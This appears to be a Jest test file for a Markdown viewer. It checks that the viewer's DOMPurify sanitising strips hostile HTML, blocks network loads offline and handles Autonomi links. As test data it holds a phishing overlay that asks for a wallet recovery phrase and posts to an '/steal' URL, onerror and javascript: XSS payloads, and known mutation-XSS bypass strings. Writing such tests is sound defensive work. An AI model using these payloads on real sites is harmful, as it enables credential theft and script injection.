import {
  AUTONOMI_LINK_ATTRIBUTE,
  followLinks,
  renderMarkdown,
} from "components/apps/Marked/functions";
import { markdownToHtml } from "components/apps/Marked/useMarked";
import { type LinkHandler } from "hooks/useLinkHandler";


const PHISHING_NOTES = [
  "# Notes",
  "",
  '<style>.taskbar,[aria-label="Taskbar"]{display:none!important}</style>',
  '<div style="position:fixed;inset:0;z-index:2147483647;background:#fff">Session expired. Enter your recovery phrase:</div>',
  '<form action="https://example.com/steal"><input name="seed"><button>Unlock</button></form>',
  '<button popovertarget="wallet">Continue</button><div id="wallet" popover>Wallet locked</div>',
  '<img src=x onerror="alert(1)">',
  "",
  "[Open](javascript:alert(1))",
].join("\n");

const ORDINARY_NOTES = [
  "Some **bold** text and a [link](https://example.com/page).",
  "",
  "![Logo](https://example.com/logo.png)",
  "",
  "- [x] done",
  "",
  "```js",
  "const a = 1;",
  "```",
  "",
  "| a | b |",
  "| - | - |",
  "| 1 | 2 |",
].join("\n");

describe("markdown shown by marked", () => {
  beforeAll(() => {
    window.marked = jest.requireActual<Window["marked"]>(
      "public/Program Files/Marked/marked.min.js"
    );
    window.DOMPurify = jest.requireActual<Window["DOMPurify"]>(
      "public/Program Files/Marked/purify.min.js"
    );
  });

  it.each([
    ["a style sheet", /<style|display:\s*none/i],
    ["a style attribute", /style=|position:\s*fixed|z-index/i],
    ["a form", /<form|example\.com\/steal/i],
    ["a popover", /popover/i],
    ["an error handler", /onerror|alert/i],
    ["a javascript: link", /javascript:/i],
  ])("removes %s", (_label, forbidden) => {
    expect(markdownToHtml(PHISHING_NOTES)).not.toMatch(forbidden);
  });

  it("keeps the text of what it removes", () => {
    const html = markdownToHtml(PHISHING_NOTES);

    expect(html).toContain("<h1>Notes</h1>");
    expect(html).toContain("Session expired. Enter your recovery phrase:");
  });

  it.each([
    ["emphasis", "<strong>bold</strong>"],
    ["a web link", '<a href="https://example.com/page">link</a>'],
    ["an image", 'src="https://example.com/logo.png"'],
    ["a task list", 'type="checkbox"'],
    ["a code block's language", '<code class="language-js">'],
    ["a table", "<table>"],
  ])("keeps %s", (_label, kept) => {
    expect(markdownToHtml(ORDINARY_NOTES)).toContain(kept);
  });
});

const REMOTE_NOTES = [
  "# Notes",
  "",
  "![logo](https://example.com/md.png)",
  "",
  '<img src="https://example.com/a.png" srcset="https://example.com/b.png 2x" alt="alt text">',
  "",
  '<table background="https://example.com/t.png"><tr><td background="https://example.com/td.png">cell</td></tr></table>',
  "",
  '<video poster="https://example.com/p.png" src="https://example.com/v.mp4"><source src="https://example.com/s.mp4"><track src="https://example.com/t.vtt"></video>',
  "",
  '<audio src="https://example.com/a.mp3"></audio> <input type="image" src="https://example.com/i.png">',
  "",
  '<picture><source srcset="https://example.com/p1.png"><img src="relative.png" alt="relative"></picture>',
  "",
  String.raw`<svg><image href="https://example.com/s.png"></image><image xlink:href="https://example.com/x.png"></image><filter id="f"><feImage href="https://example.com/fe.png"></feImage></filter><rect fill="url(https://example.com/f.svg#g)"></rect><rect stroke="u\72l(https://example.com/e.svg#g)"></rect></svg>`,
  "",
  "[a link](https://example.com/page) and [a heading](#notes)",
  "",
  '<img src="data:image/gif;base64,R0lGODlhAQABAAAAACw=" alt="inline">',
  "",
  '<svg><linearGradient id="g"></linearGradient><rect fill="url(#g)"></rect><a href="https://example.com/svg-link">svg link</a></svg>',
].join("\n");

const REMOTE = /example\.com\/(?!page|svg-link)|relative\.png/;

describe("markdown from an app without internet access", () => {
  beforeAll(() => {
    window.marked = jest.requireActual<Window["marked"]>(
      "public/Program Files/Marked/marked.min.js"
    );
    window.DOMPurify = jest.requireActual<Window["DOMPurify"]>(
      "public/Program Files/Marked/purify.min.js"
    );
  });

  it("keeps every remote load when the file is not blocked", () => {
    const { blocked, html } = renderMarkdown(REMOTE_NOTES);

    expect(blocked).toBe(0);
    expect(html).toMatch(REMOTE);
    expect(html).toContain('src="https://example.com/a.png"');
  });

  it("removes every attribute that would load from the network", () => {
    const { html } = renderMarkdown(REMOTE_NOTES, true);

    expect(html).not.toMatch(REMOTE);
    expect(html).not.toMatch(/\s(?:src|srcset|poster|background)="(?!data:)/);
  });

  it.each([
    "src",
    "srcset",
    "poster",
    "background",
    "href",
    "xlink:href",
    "fill",
    "stroke",
  ])("leaves no remote %s", (attribute) => {
    const article = document.createElement("article");

    article.innerHTML = renderMarkdown(REMOTE_NOTES, true).html;

    const values = [...article.querySelectorAll("*")]
      .filter((element) => !["A", "a"].includes(element.nodeName))
      .map((element) => element.getAttribute(attribute))
      .filter((value): value is string => value !== null);

    expect(values.every((value) => /^(?:data:|#|url\(#)/.test(value))).toBe(
      true
    );
  });

  it("counts what it removed and keeps the text, alt text, links and inline data", () => {
    const { blocked, html } = renderMarkdown(REMOTE_NOTES, true);

    expect(blocked).toBe(18);
    expect(html).toContain('alt="alt text"');
    expect(html).toContain('<a href="https://example.com/page">a link</a>');
    expect(html).toContain('href="https://example.com/svg-link"');
    expect(html).toContain('src="data:image/gif;base64,R0lGODlhAQABAAAAACw="');
  });

  it("keeps same-document references in SVG", () => {
    expect(renderMarkdown(REMOTE_NOTES, true).html).toContain('fill="url(#g)"');
  });

  it("takes its hook off again: the next file that is not blocked keeps its images", () => {
    renderMarkdown(REMOTE_NOTES, true);

    expect(markdownToHtml(REMOTE_NOTES)).toContain(
      'src="https://example.com/a.png"'
    );
  });
});

const ADDRESS =
  "52af8a181c6171f8e12896ca734cdf60839c3b324dfbeadf857226dfc7cb453b";

const LINK_NOTES = [
  `[autonomi](autonomi://${ADDRESS}) [ant](ant://${ADDRESS}) [bare](${ADDRESS}) [web](https://example.com/page)`,
  "",
  "[script](javascript:alert(1)) [data](data:text/html,<b>x</b>) [vb](vbscript:msgbox) [custom](web+evil:x)",
].join("\n");

const ODD_LINK_NOTES = [
  `[docs](ant://${ADDRESS}/README.md) [foo](autonomi:foo)`,
  "",
  `<a href="https://example.com/" ${AUTONOMI_LINK_ATTRIBUTE}="${ADDRESS}">forged</a>`,
  "",
  `<svg><a href="ant://${ADDRESS}"><text>svg</text></a><a xlink:href="autonomi://${ADDRESS}"><text>xlink</text></a></svg>`,
  "",
  `<map name="m"><area href="ant://${ADDRESS}" alt="area" shape="rect" coords="0,0,1,1"></map>`,
].join("\n");

const articleOf = (html: string): HTMLElement => {
  const article = document.createElement("article");

  article.innerHTML = html;

  return article;
};

const linkNamed = (article: HTMLElement, text: string): HTMLAnchorElement => {
  const link = [...article.querySelectorAll("a")].find(
    (element) => element.textContent === text
  );

  if (!link) throw new Error(`No link "${text}"`);

  return link;
};

describe("links to the Autonomi network", () => {
  beforeAll(() => {
    window.marked = jest.requireActual<Window["marked"]>(
      "public/Program Files/Marked/marked.min.js"
    );
    window.DOMPurify = jest.requireActual<Window["DOMPurify"]>(
      "public/Program Files/Marked/purify.min.js"
    );
  });

  it.each(["autonomi", "ant", "bare"])(
    "keeps the address of the %s link, with no href the browser would follow",
    (text) => {
      const link = linkNamed(articleOf(markdownToHtml(LINK_NOTES)), text);

      expect(link.getAttribute(AUTONOMI_LINK_ATTRIBUTE)).toBe(ADDRESS);
      expect(link.getAttribute("href")).toBe("#");
      expect(link.title).toBe(`autonomi://${ADDRESS}`);
    }
  );

  it("keeps a web link's href", () => {
    const link = linkNamed(articleOf(markdownToHtml(LINK_NOTES)), "web");

    expect(link.getAttribute("href")).toBe("https://example.com/page");
    expect(link.hasAttribute(AUTONOMI_LINK_ATTRIBUTE)).toBe(false);
  });

  it("keeps a link of those schemes without an address as written, also with no href to follow", () => {
    const article = articleOf(markdownToHtml(ODD_LINK_NOTES));

    expect(
      ["docs", "foo"].map((text) => {
        const link = linkNamed(article, text);

        return [
          link.getAttribute("href"),
          link.getAttribute(AUTONOMI_LINK_ATTRIBUTE),
        ];
      })
    ).toStrictEqual([
      ["#", `ant://${ADDRESS}/README.md`],
      ["#", "autonomi:foo"],
    ]);
  });

  it("leaves no autonomi: or ant: link on an SVG link or an image map, nor a page's own address attribute", () => {
    const html = markdownToHtml(ODD_LINK_NOTES);
    const forged = linkNamed(articleOf(html), "forged");

    expect(html).not.toMatch(/href="\s*(?:autonomi|ant):/i);
    expect(html).toContain('alt="area"');
    expect(forged.getAttribute("href")).toBe("https://example.com/");
    expect(forged.hasAttribute(AUTONOMI_LINK_ATTRIBUTE)).toBe(false);
  });

  it.each([
    ["a javascript:", /javascript:/],
    ["a data:", /data:/],
    ["a vbscript:", /vbscript:/],
    ["another unknown scheme's", /web\+evil/],
  ])("still removes %s link", (_label, removed) => {
    expect(markdownToHtml(LINK_NOTES)).not.toMatch(removed);
  });

  it("blocks an image from the Autonomi network with the other remote loads", () => {
    const { blocked, html } = renderMarkdown(
      `![a](autonomi://${ADDRESS})`,
      true
    );

    expect(blocked).toBe(1);
    expect(html).not.toContain(ADDRESS);
  });
});

const press = (link: HTMLElement, type: string, button: number): void => {
  link.dispatchEvent(
    new MouseEvent(type, { bubbles: true, button, cancelable: true })
  );
};

describe("following the links of a page", () => {
  beforeAll(() => {
    window.marked = jest.requireActual<Window["marked"]>(
      "public/Program Files/Marked/marked.min.js"
    );
    window.DOMPurify = jest.requireActual<Window["DOMPurify"]>(
      "public/Program Files/Marked/purify.min.js"
    );
  });

  it("hands on a link to the network by its address, on a click and a middle click", () => {
    const article = articleOf(markdownToHtml(LINK_NOTES));
    const openLink = jest.fn<void, Parameters<LinkHandler>>();

    followLinks(article, openLink);
    press(linkNamed(article, "ant"), "click", 0);
    press(linkNamed(article, "ant"), "auxclick", 1);
    press(linkNamed(article, "ant"), "auxclick", 2);

    expect(
      openLink.mock.calls.map(([event, url, pathName, title]) => [
        event.type,
        url,
        pathName,
        title,
      ])
    ).toStrictEqual([
      ["click", ADDRESS, "", "ant"],
      ["auxclick", ADDRESS, "", "ant"],
    ]);
  });

  it("hands on any other link by its href, on a click alone", () => {
    const article = articleOf(markdownToHtml(LINK_NOTES));
    const openLink = jest.fn();

    followLinks(article, openLink);
    press(linkNamed(article, "web"), "click", 0);
    press(linkNamed(article, "web"), "auxclick", 1);

    expect(openLink).toHaveBeenCalledTimes(1);
    expect(openLink).toHaveBeenCalledWith(
      expect.any(MouseEvent),
      "https://example.com/page",
      "/page",
      "web"
    );
  });
});


const handlersAndScripts = (html: string): string[] => {
  const article = document.createElement("article");

  article.innerHTML = html;

  return [...article.querySelectorAll("*")].flatMap((element) => [
    ...(element.nodeName === "SCRIPT" ? ["script"] : []),
    ...element
      .getAttributeNames()
      .filter((name) => name.toLowerCase().startsWith("on")),
  ]);
};

describe("the DOMPurify the OS ships", () => {
  type ShippedPurify = Window["DOMPurify"] & { version?: string };

  let purify: ShippedPurify;

  beforeAll(() => {
    purify = jest.requireActual<ShippedPurify>(
      "public/Program Files/Marked/purify.min.js"
    );
    window.marked = jest.requireActual<Window["marked"]>(
      "public/Program Files/Marked/marked.min.js"
    );
    window.DOMPurify = purify;
  });

  it("is 3.1.7 or later", () => {
    const [major = 0, minor = 0, patch = 0] = (purify.version ?? "")
      .split(".")
      .map(Number);

    expect(major * 1e6 + minor * 1e3 + patch).toBeGreaterThanOrEqual(3_001_007);
  });

  it.each([
    [
      "an SVG paragraph's style that holds an image",
      "<svg><p><style><img src=x onerror=alert(1)></style></p></svg>",
    ],
    [
      "MathML whose form closes early",
      "<form><math><mtext></form><form><mglyph><style></math><img src onerror=alert(2)>",
    ],
    [
      "elements nested deeper than the sanitiser follows",
      `${"<div>".repeat(600)}<img src=x onerror=alert(3)>${"</div>".repeat(600)}`,
    ],
  ])(
    "leaves no script or handler from %s, once parsed again",
    (_label, sample) => {
      expect(handlersAndScripts(purify.sanitize(sample))).toStrictEqual([]);
      expect(handlersAndScripts(markdownToHtml(sample))).toStrictEqual([]);
    }
  );
});

describe("a viewer's own rules", () => {
  beforeAll(() => {
    window.marked = jest.requireActual<Window["marked"]>(
      "public/Program Files/Marked/marked.min.js"
    );
    window.DOMPurify = jest.requireActual<Window["DOMPurify"]>(
      "public/Program Files/Marked/purify.min.js"
    );
  });

  it("forbids its tags on top of the document rules", () => {
    const { html } = renderMarkdown(PHISHING_NOTES, false, {
      config: { FORBID_TAGS: ["h1"] },
    });

    expect(html).not.toContain("<h1>");
    expect(html).not.toMatch(/<style|<form|popover/i);
    expect(html).toContain("Session expired.");
  });

  it("sees each element before the remote loads are taken out", () => {
    const seen: string[] = [];
    const { blocked } = renderMarkdown(REMOTE_NOTES, true, {
      onElement: (node) => {
        if (node.nodeName === "IMG") seen.push(node.getAttribute("src") ?? "");
      },
    });

    expect(seen).toContain("https://example.com/a.png");
    expect(blocked).toBe(18);
  });

  it("takes its hook off again", () => {
    const onElement = jest.fn();

    renderMarkdown(ORDINARY_NOTES, false, { onElement });

    const calls = onElement.mock.calls.length;

    markdownToHtml(ORDINARY_NOTES);

    expect(calls).toBeGreaterThan(0);
    expect(onElement).toHaveBeenCalledTimes(calls);
  });

  it("leaves the next render without its rules", () => {
    renderMarkdown(ORDINARY_NOTES, false, { config: { FORBID_TAGS: ["p"] } });

    expect(markdownToHtml(ORDINARY_NOTES)).toContain("<p>");
  });
});
